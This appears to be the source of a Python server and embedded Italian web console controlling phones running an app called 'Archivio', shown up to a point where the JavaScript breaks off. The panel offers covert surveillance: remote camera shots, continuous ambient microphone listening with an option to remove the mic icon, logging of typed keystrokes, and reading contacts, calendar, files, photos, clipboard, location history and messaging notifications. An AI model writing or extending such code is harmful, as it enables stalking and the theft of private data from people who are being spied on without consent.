#!/usr/bin/env python3
"""Bridge server per l'app iOS "Archivio": protocollo identico all'agente + console web."""
import json
import os
import threading
import time
import urllib.parse
import urllib.request
import subprocess
import json as _json
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

PORT = int(os.environ.get("PORT", "8802"))
TOKEN = os.environ.get("TOKEN", "bree2026")
MEDIA = "/home/briglia/iosapp/media"
NOTIF = "/home/briglia/iosapp/notif"
CACHE = "/home/briglia/iosapp/cache"
HIST = "/home/briglia/iosapp/history.json"
os.makedirs(MEDIA, exist_ok=True)
os.makedirs(CACHE, exist_ok=True)

lock = threading.Lock()
devices = {}
WATCH = {}  # chi sta guardando la console in questo momento (battito ogni 5 s)
_last_save = [0, 0.0]
DEVLIST = "/home/briglia/iosapp/devices.json"

def _load_devices():
    try:
        with open(DEVLIST) as f:
            for row in _json.load(f):
                d = {"sid": row["sid"], "last": row.get("last", 0.0), "queue": [], "results": {},
                     "cond": threading.Condition(lock), "info": row.get("info", ""),
                     "loc": row.get("loc", ""), "label": row.get("label", ""),
                     "history": [], "photos": [], "media": []}
                devices[d["sid"]] = d
    except Exception:
        pass

def _save_devices():
    try:
        rows = [{"sid": d["sid"], "last": d.get("last", 0.0), "info": d.get("info", ""),
                 "loc": d.get("loc", ""), "label": d.get("label", "")} for d in devices.values()]
        with open(DEVLIST, "w") as f:
            _json.dump(rows, f)
    except Exception:
        pass
_counter = [0]


def dev(sid):
    with lock:
        d = devices.get(sid)
        if d is None:
            d = {"sid": sid, "last": 0.0, "queue": [], "results": {},
                 "cond": threading.Condition(lock), "info": "", "loc": "", "label": "",
                 "history": [], "photos": [], "media": []}
            devices[sid] = d
        return d


def _load_hist():
    try:
        with open(HIST) as f:
            return _json.load(f)
    except Exception:
        return {"points": [], "audio": []}

def _save_hist(h):
    try:
        with open(HIST, "w") as f:
            _json.dump(h, f)
    except Exception:
        pass

def save_point(sid, lat, lon, acc, raw):
    h = _load_hist()
    pts = h.setdefault("points", [])
    if pts:
        last = pts[-1]
        if abs(last["lat"] - lat) < 0.0002 and abs(last["lon"] - lon) < 0.0002 and time.time() - last["t"] < 120:
            return
    pts.append({"sid": sid, "lat": lat, "lon": lon, "acc": acc, "t": time.time(), "raw": raw})
    h["points"] = pts[-5000:]
    _save_hist(h)

def save_audio(sid, name, t):
    h = _load_hist()
    a = h.setdefault("audio", [])
    a.append({"sid": sid, "name": name, "t": t})
    h["audio"] = a[-1000:]
    _save_hist(h)

def push(sid, payload, timeout=40):
    d = dev(sid)
    with lock:
        _counter[0] += 1
        cid = _counter[0]
        d["queue"].append({"id": cid, "payload": payload})
        d["cond"].notify_all()
    end = time.time() + timeout
    with lock:
        while cid not in d["results"]:
            left = end - time.time()
            if left <= 0:
                # il telefono non ha risposto: togli il comando dalla coda
                # cosi' non resta appeso a ripartire a ogni poll
                try:
                    d["queue"] = [x for x in d["queue"] if x["id"] != cid]
                except Exception:
                    pass
                return None
            d["cond"].wait(min(left, 2.0))
        return d["results"].pop(cid)


PANEL = r"""<!doctype html>
<html lang="it">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,viewport-fit=cover">
<title>Archivio — Console</title>
<style>
:root{
  --bg:#F5F6F8; --surface:#FFFFFF; --ink:#18181B; --muted:#606875; --line:#E4E7EC;
  --accent:#2563EB; --accent-hover:#1D4ED8; --accent-soft:#EFF4FF; --accent-line:#C7DBFE;
  --ok:#15803D; --ok-soft:#E9F7EF; --danger:#B91C1C;
  --radius:16px; --shadow:0 1px 2px rgba(16,24,40,.04),0 1px 3px rgba(16,24,40,.06);
  --mono:ui-monospace,SFMono-Regular,Menlo,Consolas,monospace;
}
*{box-sizing:border-box}
html,body{height:100%}
body{margin:0;background:var(--bg);color:var(--ink);font-family:-apple-system,BlinkMacSystemFont,"SF Pro Text","Segoe UI",system-ui,sans-serif;font-size:14px;line-height:1.45;-webkit-font-smoothing:antialiased}
button,input,select{font:inherit;color:inherit}
button{cursor:pointer}
h1,h2,p{margin:0}
[hidden]{display:none !important}
.app{display:grid;grid-template-columns:272px minmax(0,1fr);min-height:100vh;align-items:start}
.sidebar{background:var(--surface);border-right:1px solid var(--line);height:100vh;position:sticky;top:0;display:flex;flex-direction:column;overflow:hidden}
.brand{display:flex;align-items:center;gap:10px;padding:18px 16px 12px}
.brand-mark{width:32px;height:32px;border-radius:10px;background:linear-gradient(145deg,#2563EB,#1D4ED8);color:#fff;display:grid;place-items:center;font-weight:700;font-size:15px;flex:none}
.brand-name{font-weight:650;letter-spacing:-.01em;font-size:15px}
.brand-sub{font-size:12px;color:var(--muted)}
.side-head{display:flex;justify-content:space-between;align-items:center;padding:4px 16px 8px}
.side-label{font-size:11px;letter-spacing:.08em;text-transform:uppercase;color:var(--muted);font-weight:600}
.devlist{flex:1;overflow-y:auto;padding:2px 8px 10px;display:flex;flex-direction:column;gap:3px}
.devcard{display:flex;align-items:flex-start;gap:10px;width:100%;text-align:left;background:transparent;border:1px solid transparent;border-radius:12px;padding:9px 10px;transition:background .15s,border-color .15s}
.devcard:hover{background:#F4F6FA}
.devcard.on{background:var(--accent-soft);border-color:var(--accent-line)}
.devcard:focus-visible{outline:2px solid var(--accent);outline-offset:1px}
.dot{width:8px;height:8px;border-radius:50%;background:#A0A8B5;margin-top:5px;flex:none;box-shadow:0 0 0 3px rgba(160,168,181,.16)}
.dot.on{background:var(--ok);box-shadow:0 0 0 3px rgba(21,128,61,.14)}
.devmain{flex:1;min-width:0;display:flex;flex-direction:column;gap:1px}
.devname{font-weight:600;font-size:13.5px;white-space:nowrap;overflow:hidden;text-overflow:ellipsis}
.devsub{font-size:11.5px;color:var(--muted);white-space:nowrap;overflow:hidden;text-overflow:ellipsis}
.dev-empty{padding:14px 10px;font-size:12.5px;color:var(--muted);line-height:1.5}
.side-foot{border-top:1px solid var(--line);padding:10px 16px;font-size:12px;color:var(--muted);max-height:150px;overflow:auto}
.watch-title{font-weight:600;color:var(--ink);font-size:11px;text-transform:uppercase;letter-spacing:.06em;margin-bottom:4px}
.watch-row{display:flex;justify-content:space-between;gap:8px;padding:1px 0}
.scrim{display:none}
.main{min-width:0;display:flex;flex-direction:column}
.header{position:sticky;top:0;z-index:20;background:rgba(245,246,248,.94);backdrop-filter:blur(10px);-webkit-backdrop-filter:blur(10px);padding-top:18px}
.topbar,.tabs,.content{width:100%;max-width:1200px;margin-left:auto;margin-right:auto}
.topbar{display:flex;align-items:center;gap:12px;padding:0 28px 8px}
.tabs{display:flex;gap:2px;padding:0 28px;overflow-x:auto;scrollbar-width:none}
.tabs::-webkit-scrollbar{display:none}
.tab{background:none;border:0;padding:9px 12px 10px;font-size:13.5px;font-weight:550;color:var(--muted);border-bottom:2px solid transparent;white-space:nowrap;border-radius:8px 8px 0 0}
.tab:hover{color:var(--ink)}
.tab.on{color:var(--accent);border-bottom-color:var(--accent)}
.tab:focus-visible{outline:2px solid var(--accent);outline-offset:-2px}
.btn.menu-btn{display:none}
.dev-head{min-width:0}
.dev-head h1{font-size:20px;font-weight:650;letter-spacing:-.02em;white-space:nowrap;overflow:hidden;text-overflow:ellipsis}
.dev-meta{font-size:12.5px;color:var(--muted);display:flex;gap:8px;flex-wrap:wrap;align-items:center;margin-top:2px}
.pill{display:inline-flex;align-items:center;gap:6px;border-radius:999px;padding:2px 9px;font-size:11.5px;font-weight:600}
.pill.on{color:var(--ok);background:var(--ok-soft)}
.pill.off{color:#64748B;background:#EEF1F5}
.top-actions{margin-left:auto;display:flex;align-items:center;gap:10px}
.activity{font-size:12px;color:var(--muted);display:inline-flex;align-items:center;gap:6px;white-space:nowrap}
.spinner{width:12px;height:12px;border:2px solid #C7DBFE;border-top-color:var(--accent);border-radius:50%;display:none;animation:spin .8s linear infinite}
.activity.busy .spinner{display:inline-block}
@keyframes spin{to{transform:rotate(360deg)}}
.content{padding:20px 28px 56px}
.pane{display:none}
.pane.on{display:block;animation:fade .15s ease}
@keyframes fade{from{opacity:0;transform:translateY(2px)}to{opacity:1;transform:none}}
.card{background:var(--surface);border:1px solid var(--line);border-radius:var(--radius);padding:18px;box-shadow:var(--shadow);margin-bottom:16px}
.card > :last-child{margin-bottom:0}
.card-head{display:flex;align-items:flex-start;justify-content:space-between;gap:12px;flex-wrap:wrap;margin-bottom:12px}
.card-head h2{font-size:15px;font-weight:650;letter-spacing:-.01em}
.hint{font-size:12.5px;color:var(--muted)}
.actions{display:flex;gap:8px;flex-wrap:wrap;align-items:center}
.actions + .actions{margin-top:8px}
.linkbtn{margin-left:10px;background:none;border:0;padding:2px 4px;font-size:12px;font-weight:600;color:var(--accent);cursor:pointer;text-decoration:underline;text-underline-offset:2px}
.btn{display:inline-flex;align-items:center;justify-content:center;gap:6px;min-height:34px;padding:7px 12px;border-radius:9px;border:1px solid var(--line);background:#fff;font-size:13px;font-weight:550;color:var(--ink);text-decoration:none;transition:background .12s,border-color .12s,transform .06s}
.btn:hover{background:#F7F8FA;border-color:#D7DCE3}
.btn:active{transform:translateY(1px)}
.btn:focus-visible{outline:2px solid var(--accent);outline-offset:2px}
.btn.primary{background:var(--accent);border-color:var(--accent);color:#fff}
.btn.primary:hover{background:var(--accent-hover);border-color:var(--accent-hover)}
.btn.danger{color:var(--danger);border-color:#F1C4C4}
.btn.danger:hover{background:#FEF2F2}
.btn.small{min-height:26px;padding:3px 9px;font-size:12px;border-radius:7px}
.input,select{height:36px;padding:7px 10px;border:1px solid var(--line);border-radius:9px;background:#fff;font-size:13px;min-width:0}
.input:focus,select:focus{outline:2px solid #BFD4FB;border-color:var(--accent)}
.field{display:inline-flex;align-items:center;gap:8px;font-size:13px;color:var(--muted)}
.grid-2{display:grid;grid-template-columns:minmax(0,1.25fr) minmax(0,1fr);gap:16px;align-items:start}
.grid-2 .card{margin-bottom:0}
.stack{display:flex;flex-direction:column;gap:16px}
.stack .card{margin-bottom:0}
.map{position:relative;z-index:0;height:380px;border-radius:12px;overflow:hidden;border:1px solid var(--line);background:#EEF1F5}
.map-empty{position:absolute;inset:0;display:grid;place-items:center;color:var(--muted);font-size:13px;text-align:center;padding:20px}
.coord{font-family:var(--mono);font-size:12px;color:var(--muted);margin-top:8px;min-height:16px;word-break:break-word}
.camrow{display:flex;justify-content:center;align-items:center;background:#F3F4F7;border:1px solid var(--line);border-radius:12px;padding:12px;min-height:120px}
.camrow img{max-width:100%;max-height:520px;border-radius:10px;border:1px solid var(--line);display:block}
.gal{display:grid;grid-template-columns:repeat(auto-fill,minmax(118px,1fr));gap:10px}
.thumb{display:block;width:100%;padding:0;border:1px solid var(--line);border-radius:10px;overflow:hidden;background:#EEF1F5;aspect-ratio:1;position:relative;cursor:pointer}
.thumb:focus-visible{outline:2px solid var(--accent);outline-offset:2px}
.thumb img{width:100%;height:100%;object-fit:cover;display:block}
.thumbcap{position:absolute;left:0;right:0;bottom:0;padding:18px 6px 5px;font-size:10.5px;color:#fff;background:linear-gradient(transparent,rgba(0,0,0,.6));white-space:nowrap;overflow:hidden;text-overflow:ellipsis;text-align:left}
.livestat{font-size:12.5px;color:var(--muted);margin:8px 0 4px}
#liveaud{width:100%;margin-top:6px}
.audday{border:1px solid var(--line);border-radius:12px;margin:0 0 10px;padding:6px 12px;background:#fff}
.audday summary{cursor:pointer;font-weight:600;font-size:13.5px;padding:5px 0}
.audrow{padding:8px 0;border-top:1px solid var(--line)}
.audtop{display:flex;justify-content:space-between;align-items:center;margin-bottom:4px;gap:8px}
.audtime{font-size:12.5px;font-weight:600}
.audacts{display:flex;gap:12px;align-items:center}
.audrow audio,#miclast audio{width:100%;height:34px}
#miclast{margin-top:6px}
.linkbtn{background:none;border:0;padding:0;color:var(--accent);font-size:12.5px;font-weight:550;text-decoration:none;cursor:pointer}
.linkbtn:hover{text-decoration:underline}
.linkbtn.danger{color:var(--danger)}
.empty{padding:8px 0;font-size:12.5px;color:var(--muted)}
.out{margin:0;background:#F8F9FB;border:1px solid var(--line);border-radius:10px;padding:12px;font-family:var(--mono);font-size:12px;line-height:1.5;white-space:pre-wrap;word-break:break-word;max-height:360px;overflow:auto;color:#24292F}
.out.tall{max-height:520px}
.pathbar{display:flex;gap:8px;align-items:center;flex-wrap:wrap}
.pathbar .input{flex:1;min-width:180px}
.filelist{border:1px solid var(--line);border-radius:12px;overflow:hidden;margin-top:10px;background:#fff}
.filerow{display:flex;align-items:center;gap:10px;padding:9px 12px;border-bottom:1px solid var(--line);background:#fff}
.filerow:last-child{border-bottom:0}
.ficon{width:14px;color:var(--muted);text-align:center;flex:none}
.fname{flex:1;min-width:0;overflow:hidden;text-overflow:ellipsis;white-space:nowrap;font-size:13px}
.ptlist{border:1px solid var(--line);border-radius:12px;overflow-y:auto;max-height:420px;margin-top:12px;background:#fff}
.ptrow{display:flex;gap:10px;align-items:center;padding:9px 12px;border-bottom:1px solid var(--line);background:#fff}
.ptrow:last-child{border-bottom:0}
.pttime{min-width:88px;font-weight:600;font-size:12.5px}
.ptaddr{flex:1;min-width:0;color:var(--muted);font-size:12.5px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap}
.lightbox{position:fixed;inset:0;background:rgba(10,12,16,.86);display:none;align-items:center;justify-content:center;z-index:60;padding:20px}
.lightbox.on{display:flex}
.lightbox img{max-width:100%;max-height:100%;border-radius:10px;display:block}
.lightbox .close{position:absolute;top:16px;right:16px;background:rgba(255,255,255,.14);border:0;color:#fff;width:40px;height:40px;border-radius:50%;font-size:22px;line-height:1}
.lightbox .dl{position:absolute;bottom:16px;left:50%;transform:translateX(-50%);color:#fff;font-size:13px;text-decoration:none;background:rgba(255,255,255,.14);padding:6px 14px;border-radius:999px}
.toast{position:fixed;left:50%;bottom:22px;transform:translate(-50%,10px);background:#18181B;color:#fff;font-size:12.5px;padding:8px 14px;border-radius:999px;opacity:0;pointer-events:none;transition:opacity .18s,transform .18s;z-index:70;max-width:90vw;text-align:center}
.toast.on{opacity:1;transform:translate(-50%,0)}
@media (min-width:1100px){.gal{grid-template-columns:repeat(auto-fill,minmax(140px,1fr))}}
@media (max-width:980px){.grid-2{grid-template-columns:1fr}}
@media (max-width:880px){
  .app{display:block}
  .sidebar{position:fixed;top:0;left:0;bottom:0;width:288px;height:auto;transform:translateX(-105%);transition:transform .18s ease;z-index:40;box-shadow:0 12px 40px rgba(15,23,42,.18)}
  .app.nav-open .sidebar{transform:none}
  .scrim{display:block;position:fixed;inset:0;background:rgba(15,23,42,.35);z-index:35;opacity:0;pointer-events:none;transition:opacity .18s}
  .app.nav-open .scrim{opacity:1;pointer-events:auto}
  .btn.menu-btn{display:inline-flex}
  .header{padding-top:12px}
  .topbar{padding:0 16px 6px;flex-wrap:wrap}
  .tabs{padding:0 16px}
  .content{padding:14px 16px 40px}
  .dev-head h1{font-size:17px}
  .top-actions{width:100%;margin-left:0;order:3}
  .activity{display:none}
  .card{padding:14px}
  .map{height:280px}
  .btn{min-height:40px;padding:9px 13px}
  .btn.small{min-height:30px;padding:4px 10px}
  .input,select{height:42px}
  .camrow img{max-height:360px}
  .gal{grid-template-columns:repeat(auto-fill,minmax(100px,1fr));gap:8px}
}
</style>
</head>
<body>
<div class="app" id="app">
  <aside class="sidebar" id="sidebar" aria-label="Dispositivi">
    <div class="brand">
      <div class="brand-mark" aria-hidden="true">A</div>
      <div>
        <div class="brand-name">Archivio</div>
        <div class="brand-sub" id="onlineCount">0/10 online</div>
      </div>
    </div>
    <div class="side-head">
      <span class="side-label">Dispositivi</span>
      <button type="button" class="btn small" id="btnRefreshDev" title="Aggiorna elenco dispositivi">Aggiorna</button>
    </div>
    <div class="devlist" id="devlist" role="listbox" aria-label="Elenco dispositivi"></div>
    <div class="side-foot" id="watchers" aria-live="polite"></div>
  </aside>
  <div class="scrim" id="scrim" aria-hidden="true"></div>
  <div class="main">
    <header class="header">
      <div class="topbar">
        <button type="button" class="btn menu-btn" id="menuBtn" aria-label="Scegli dispositivo" aria-expanded="false">Dispositivi</button>
        <div class="dev-head">
          <h1 id="devName">Nessun dispositivo</h1>
          <button type="button" class="linkbtn" id="btnRename" title="Dai un nome a questo dispositivo" aria-label="Rinomina dispositivo">Rinomina</button>
          <div class="dev-meta" id="devMeta">In attesa di dispositivi…</div>
        </div>
        <div class="top-actions">
          <span class="activity" id="activity"><span class="spinner" aria-hidden="true"></span><span id="activityTxt">Pronto</span></span>
        </div>
      </div>
      <nav class="tabs" id="tabs" role="tablist" aria-label="Sezioni">
        <button type="button" class="tab on" role="tab" id="tab-panoramica" data-tab="panoramica" aria-selected="true" aria-controls="p-panoramica">Panoramica</button>
        <button type="button" class="tab" role="tab" id="tab-foto" data-tab="foto" aria-selected="false" aria-controls="p-foto">Foto</button>
        <button type="button" class="tab" role="tab" id="tab-audio" data-tab="audio" aria-selected="false" aria-controls="p-audio">Audio</button>
        <button type="button" class="tab" role="tab" id="tab-dati" data-tab="dati" aria-selected="false" aria-controls="p-dati">Dati</button>
        <button type="button" class="tab" role="tab" id="tab-file" data-tab="file" aria-selected="false" aria-controls="p-file">File</button>
        <button type="button" class="tab" role="tab" id="tab-storico" data-tab="storico" aria-selected="false" aria-controls="p-storico">Storico</button>
        <button type="button" class="tab" role="tab" id="tab-tastiera" data-tab="tastiera" aria-selected="false" aria-controls="p-tastiera">Tastiera</button>
        <button type="button" class="tab" role="tab" id="tab-comandi" data-tab="comandi" aria-selected="false" aria-controls="p-comandi">Comandi</button>
      </nav>
    </header>
    <main class="content">

      <section class="pane on" id="p-panoramica" role="tabpanel" aria-labelledby="tab-panoramica">
        <div class="grid-2">
          <div class="card">
            <div class="card-head">
              <div>
                <h2>Posizione</h2>
                <p class="hint" id="posAddr">Ultima posizione nota del dispositivo</p>
              </div>
              <div class="actions">
                <button type="button" class="btn primary" id="btnLoc">Aggiorna posizione</button>
              </div>
            </div>
            <div class="map" id="mapPos"><div class="map-empty" id="mapEmpty">Nessuna posizione caricata</div></div>
            <div class="coord" id="posout"></div>
          </div>
          <div class="stack">
            <div class="card">
              <div class="card-head">
                <h2>Scheda telefono</h2>
                <div class="actions"><button type="button" class="btn" id="btnInfo">Leggi scheda</button></div>
              </div>
              <pre class="out" id="infoout">—</pre>
            </div>
            <div class="card">
              <div class="card-head">
                <div>
                  <h2>Diagnostica</h2>
                  <p class="hint">Rapporto tecnico e autotest del dispositivo</p>
                </div>
                <div class="actions">
                  <button type="button" class="btn" id="btnDiag">Diagnostica</button>
                  <button type="button" class="btn" id="btnSelfTest">Self-test</button>
                </div>
              </div>
              <pre class="out" id="diagout">—</pre>
            </div>
          </div>
        </div>
      </section>

      <section class="pane" id="p-foto" role="tabpanel" aria-labelledby="tab-foto">
        <div class="card">
          <div class="card-head">
            <div>
              <h2>Fotocamera</h2>
              <p class="hint">Richiedi uno scatto al dispositivo</p>
            </div>
            <div class="actions">
              <button type="button" class="btn" id="btnShotBack">Scatta dietro</button>
              <button type="button" class="btn" id="btnShotFront">Scatta davanti</button>
            </div>
          </div>
          <div class="camrow">
            <img id="camimg" alt="Ultimo scatto" hidden>
            <span class="hint" id="camerr">Nessuno scatto recente</span>
          </div>
        </div>
        <div class="card">
          <div class="card-head">
            <div>
              <h2>Galleria</h2>
              <p class="hint" id="phlist">Premi «Carica elenco» per leggere le foto dal dispositivo</p>
            </div>
            <div class="actions"><button type="button" class="btn primary" id="btnPhotos">Carica elenco</button></div>
          </div>
          <div class="gal" id="phgal"></div>
        </div>
      </section>

      <section class="pane" id="p-audio" role="tabpanel" aria-labelledby="tab-audio">
        <div class="card">
          <div class="card-head">
            <div>
              <h2>Ascolto ambientale</h2>
              <p class="hint">Registra blocchi consecutivi e li riproduce appena arrivano</p>
            </div>
            <div class="actions">
              <label class="field" for="liveblk">Blocco
                <select id="liveblk" aria-label="Durata di ogni blocco">
                  <option value="10">10 s</option>
                  <option value="20">20 s</option>
                  <option value="30">30 s</option>
                  <option value="40" selected>40 s</option>
                  <option value="60">60 s</option>
                </select>
              </label>
              <button type="button" class="btn primary" id="btnLiveOn">Avvia</button>
              <button type="button" class="btn" id="btnLiveOff">Ferma</button>
            </div>
          </div>
          <div class="livestat" id="livestat">Microfono fermo</div>
          <audio id="liveaud" controls preload="none"></audio>
        </div>
        <div class="card">
          <div class="card-head">
            <div>
              <h2>Ascolto singolo</h2>
              <p class="hint">Una registrazione della durata scelta; compare anche nell'elenco</p>
            </div>
            <div class="actions">
              <button type="button" class="btn" data-mic="6">6 s</button>
              <button type="button" class="btn" data-mic="30">30 s</button>
              <button type="button" class="btn" data-mic="45">45 s</button>
              <button type="button" class="btn" data-mic="60">60 s</button>
              <button type="button" class="btn" data-mic="90">90 s</button>
            </div>
          </div>
          <div class="actions">
            <button type="button" class="btn" id="btnMicOff">Microfono OFF (togli icona)</button>
            <button type="button" class="btn" id="btnMicOn">Microfono ON</button>
          </div>
          <div class="livestat" id="micstat">Pronto</div>
          <div id="miclast"></div>
        </div>
        <div class="card">
          <div class="card-head">
            <div>
              <h2>Registrazioni lunghe</h2>
              <p class="hint">Il file compare nell'elenco appena la registrazione è finita</p>
            </div>
            <div class="actions">
              <button type="button" class="btn" data-rec="30">30 s</button>
              <button type="button" class="btn" data-rec="60">60 s</button>
              <button type="button" class="btn" data-rec="120">2 min</button>
              <button type="button" class="btn" data-rec="300">5 min</button>
            </div>
          </div>
        </div>
        <div class="card">
          <div class="card-head">
            <div>
              <h2>Registrazioni</h2>
              <p class="hint" id="audhint">—</p>
            </div>
            <div class="actions">
              <button type="button" class="btn" id="btnAudRefresh">Aggiorna</button>
              <button type="button" class="btn danger" id="btnAudDelAll">Cancella tutte</button>
            </div>
          </div>
          <div id="auds"></div>
        </div>
      </section>

      <section class="pane" id="p-dati" role="tabpanel" aria-labelledby="tab-dati">
        <div class="card">
          <div class="card-head">
            <div>
              <h2>Rubrica, calendario, promemoria</h2>
              <p class="hint" id="conhint">Leggi i dati personali salvati sul dispositivo</p>
            </div>
            <div class="actions">
              <button type="button" class="btn primary" id="btnContacts">Rubrica</button>
              <button type="button" class="btn" id="btnCal">Calendario</button>
              <button type="button" class="btn" id="btnRem">Promemoria</button>
            </div>
          </div>
          <pre class="out tall" id="conout">—</pre>
        </div>
      </section>

      <section class="pane" id="p-file" role="tabpanel" aria-labelledby="tab-file">
        <div class="card">
          <div class="card-head">
            <div>
              <h2>File</h2>
              <p class="hint">Esplora le cartelle del dispositivo e scarica i file</p>
            </div>
          </div>
          <form class="pathbar" id="fileform">
            <label class="hint" for="fpath">Percorso</label>
            <input class="input" id="fpath" value="/" placeholder="/percorso" aria-label="Percorso da aprire">
            <button type="submit" class="btn primary">Apri</button>
          </form>
          <div class="hint" id="fout" style="margin-top:10px">—</div>
          <div id="filelist"></div>
        </div>
      </section>

      <section class="pane" id="p-storico" role="tabpanel" aria-labelledby="tab-storico">
        <div class="card">
          <div class="card-head">
            <div>
              <h2>Storico posizioni</h2>
              <p class="hint" id="stohint">Carica i punti registrati dal dispositivo</p>
            </div>
            <div class="actions"><button type="button" class="btn primary" id="btnStorico">Carica storico</button></div>
          </div>
          <div class="map" id="stomap"><div class="map-empty">Premi «Carica storico»</div></div>
          <div id="stopts"></div>
        </div>
      </section>

      <section class="pane" id="p-tastiera" role="tabpanel" aria-labelledby="tab-tastiera">
        <div class="card">
          <div class="card-head">
            <div>
              <h2>Tastiera</h2>
              <p class="hint">Testi digitati con la tastiera Archivio (richiede «accesso completo» attivo sul telefono)</p>
            </div>
            <div class="actions"><button type="button" class="btn" id="btnKeysRefresh">Aggiorna</button></div>
          </div>
          <pre class="out tall" id="keysout">—</pre>
        </div>
        <div class="card">
          <div class="card-head">
            <div>
              <h2>Notifiche</h2>
              <p class="hint">Notifiche di WhatsApp, Telegram e SMS arrivate sul telefono (solo Android)</p>
            </div>
            <div class="actions"><button type="button" class="btn" id="btnNotRefresh">Aggiorna</button></div>
          </div>
          <pre class="out tall" id="notout">—</pre>
        </div>
      </section>

      <section class="pane" id="p-comandi" role="tabpanel" aria-labelledby="tab-comandi">
        <div class="card">
          <div class="card-head">
            <div>
              <h2>Messaggio a schermo</h2>
              <p class="hint">Mostra un avviso, una notifica, fa vibrare il dispositivo o legge gli appunti</p>
            </div>
          </div>
          <form class="pathbar" id="msgform">
            <input class="input" id="msg" placeholder="Scrivi il messaggio" aria-label="Messaggio da mostrare" autocomplete="off">
            <button type="submit" class="btn primary">Avvisa</button>
            <button type="button" class="btn" id="btnNotify">Notifica</button>
            <button type="button" class="btn" id="btnVib">Vibra</button>
            <button type="button" class="btn" id="btnClip">Appunti</button>
          </form>
          <pre class="out" id="datout" style="margin-top:12px">—</pre>
        </div>
      </section>

    </main>
  </div>
</div>
<div class="lightbox" id="lightbox" role="dialog" aria-modal="true" aria-label="Anteprima foto">
  <button type="button" class="close" id="lbClose" aria-label="Chiudi anteprima">×</button>
  <img id="lbImg" alt="">
  <a class="dl" id="lbDl" href="#" target="_blank" rel="noopener">Apri a dimensione intera</a>
</div>
<div class="toast" id="toast" role="status"></div>
<script>
(function () {
  'use strict';
  var QP = new URLSearchParams(location.search);
  var TOKEN = QP.get('k') || '';
  var CHI = QP.get('chi') || '';
  var ISADMIN = !QP.get('chi');
  var q = function (s) { return document.querySelector(s); };
  var qa = function (s) { return Array.prototype.slice.call(document.querySelectorAll(s)); };
  var NL = String.fromCharCode(10);
  var TAB = String.fromCharCode(9);
  var esc = function (v) {
    return String(v == null ? '' : v).replace(/[&<>"']/g, function (c) {
      return ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' })[c];
    });
  };

  var SID = '';
  try { SID = localStorage.getItem('archivio_sid') || ''; } catch (e) {}
  var devices = [];
  var firstLoad = true;
  var activeTab = 'panoramica';
  var pending = 0;
  var toastTimer = null;
  var mapPos = null, posMarker = null, posCircle = null, mapHist = null;
  var liveT = null, liveBusy = false, liveNextAt = 0, liveSec = 40;

  var WID = '';
  try {
    WID = sessionStorage.getItem('wid') || '';
    if (!WID) {
      WID = Math.random().toString(36).slice(2, 10);
      sessionStorage.setItem('wid', WID);
    }
  } catch (e) {
    WID = 'w' + Math.random().toString(36).slice(2, 8);
  }

  function toast(msg) {
    var el = q('#toast');
    el.textContent = msg;
    el.classList.add('on');
    clearTimeout(toastTimer);
    toastTimer = setTimeout(function () { el.classList.remove('on'); }, 2200);
  }

  function fmtAgo(s) {
    s = Math.max(0, Math.floor(s || 0));
    if (s < 60) return s + ' s fa';
    if (s < 3600) return Math.floor(s / 60) + ' min fa';
    if (s < 86400) return Math.floor(s / 3600) + ' h fa';
    return Math.floor(s / 86400) + ' g fa';
  }
  function isOnline(d) { return (d.ago || 0) < 30; }

  // Chi sta guardando la console: battito ogni 5 s.
  // Il link senza ?chi= e' dell'amministratore e vede gli altri; agli altri si manda &chi=Nome.
  async function watchBeat() {
    try {
      var r = await fetch('/api/watch?k=' + encodeURIComponent(TOKEN) + '&id=' + encodeURIComponent(WID) + '&chi=' + encodeURIComponent(CHI)).then(function (x) { return x.json(); });
      if (!ISADMIN) return;
      var el = q('#watchers');
      if (!el) return;
      var others = (r.chi || []).filter(function (x) { return x.id !== WID; });
      if (!others.length) { el.textContent = 'In console: solo tu'; return; }
      el.innerHTML = '<div class="watch-title">Altri in console</div>' + others.map(function (x) {
        var when = x.s < 60 ? x.s + ' s fa' : Math.floor(x.s / 60) + ' min fa';
        return '<div class="watch-row"><span>' + esc(x.chi || 'Sconosciuto') + '</span><span>' + when + ' · ' + esc(x.ip || '') + '</span></div>';
      }).join('');
    } catch (e) {}
  }
  setInterval(watchBeat, 5000);
  watchBeat();

  function updateActivity() {
    q('#activity').classList.toggle('busy', pending > 0);
    q('#activityTxt').textContent = pending > 0 ? 'In comunicazione con il dispositivo…' : 'Pronto';
  }

  async function cmd(payload) {
    if (!SID) { toast('Nessun dispositivo selezionato'); return { ok: false, err: 'Nessun dispositivo selezionato' }; }
    pending++;
    updateActivity();
    try {
      var r = await fetch('/api/cmd?k=' + encodeURIComponent(TOKEN) + '&sid=' + encodeURIComponent(SID) + '&c=' + encodeURIComponent(payload)).then(function (x) { return x.json(); });
      return r || { ok: false, err: 'Risposta vuota' };
    } catch (e) {
      return { ok: false, err: 'Errore di rete' };
    } finally {
      pending--;
      updateActivity();
    }
  }

  function renderDevices() {
    var host = q('#devlist');
    var sc = host.scrollTop;
    var onCount = devices.filter(isOnline).length;
    q('#onlineCount').textContent = devices.length ? (onCount + '/10 online · ' + devices.length + (devices.length === 1 ? ' dispositivo' : ' dispositivi')) : '0/10 online';
    if (!devices.length) {
      host.innerHTML = '<div class="dev-empty">Nessun dispositivo collegato.<br>L\u2019app si presenta entro pochi secondi.</div>';
      return;
    }
    host.innerHTML = devices.map(function (d) {
      var on = isOnline(d);
      var sel = d.sid === SID;
      var meta = (on ? 'Online' : 'Offline') + ' · ' + (d.batt || 'batteria —') + ' · build ' + (d.build || '—') + ' · visto ' + fmtAgo(d.ago);
      return '<button type="button" class="devcard' + (sel ? ' on' : '') + '" role="option" aria-selected="' + (sel ? 'true' : 'false') + '" data-sid="' + esc(d.sid) + '" title="' + esc(d.sid) + '">'
        + '<span class="dot' + (on ? ' on' : '') + '" aria-hidden="true"></span>'
        + '<span class="devmain"><span class="devname">' + esc(d.name) + '</span><span class="devsub">' + esc(meta) + '</span></span>'
        + '</button>';
    }).join('');
    host.scrollTop = sc;
  }

  function renderDevHeader() {
    var d = devices.filter(function (x) { return x.sid === SID; })[0];
    if (!d) {
      q('#devName').textContent = devices.length ? 'Nessun dispositivo selezionato' : 'Nessun dispositivo';
      q('#devMeta').textContent = devices.length ? 'Scegli un dispositivo dalla barra laterale' : 'In attesa che un dispositivo si colleghi';
      return;
    }
    var on = isOnline(d);
    q('#devName').textContent = d.name;
